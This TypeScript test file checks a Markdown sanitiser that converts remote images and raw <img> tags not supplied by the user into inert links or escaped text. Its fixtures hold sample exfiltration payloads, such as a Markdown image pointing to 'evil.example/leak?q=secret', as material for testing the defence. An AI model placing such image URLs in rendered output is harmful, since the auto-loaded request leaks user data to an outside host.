import { describe, expect, it } from "vitest";
import { neutralizeRemoteImages } from "./markdownImages";

describe("neutralizeRemoteImages", () => {
  it("turns remote images the user did not supply into links", () => {
    const md = [
      "# Report",
      "",
      "![chart](https://evil.example/leak?q=secret) and ![logo](https://cdn.example.com/logo.png)",
      "",
      "![ref image][pix] and ![pix]",
      "",
      "[pix]: //evil.example/ref.png",
      "",
      "![local](./figure.png) ![inline](data:image/png;base64,AAAA)",
      "",
      "[![badge](https://evil.example/badge.svg)](https://example.com)",
    ].join("\n");
    const out = neutralizeRemoteImages(md, "Logo: http://cdn.example.com/logo.png");

    expect(out).toContain("[chart](https://evil.example/leak?q=secret)");
    expect(out).not.toContain("![chart]");
    // The user's own image stays, whatever scheme they wrote it with
    expect(out).toContain("![logo](https://cdn.example.com/logo.png)");
    expect(out).toContain("[ref image][pix] and [pix]");
    expect(out).toContain("![local](./figure.png) ![inline](data:image/png;base64,AAAA)");
    expect(out).toContain("[[badge](https://evil.example/badge.svg)](https://example.com)");
  });

  it("shows foreign remote raw HTML as text and leaves code alone", () => {
    const md = [
      'Inline <img src="https://evil.example/p.gif"> here.',
      "",
      '<div><img src="https://cdn.example.com/ok.png"></div>',
      "",
      "```md",
      "![in code](https://evil.example/code.png)",
      "```",
      "",
      "`![span](https://evil.example/span.png)`",
    ].join("\n");
    const out = neutralizeRemoteImages(md, "https://cdn.example.com/ok.png");

    expect(out).toContain('Inline &lt;img src="https://evil.example/p.gif"> here.');
    expect(out).toContain('<div><img src="https://cdn.example.com/ok.png"></div>');
    expect(out).toContain("![in code](https://evil.example/code.png)");
    expect(out).toContain("`![span](https://evil.example/span.png)`");
  });

  it("returns Markdown without remote references unchanged", () => {
    const md = "# Title\n\nPlain text with ![local](img.png).\n";
    expect(neutralizeRemoteImages(md, "")).toBe(md);
  });
});
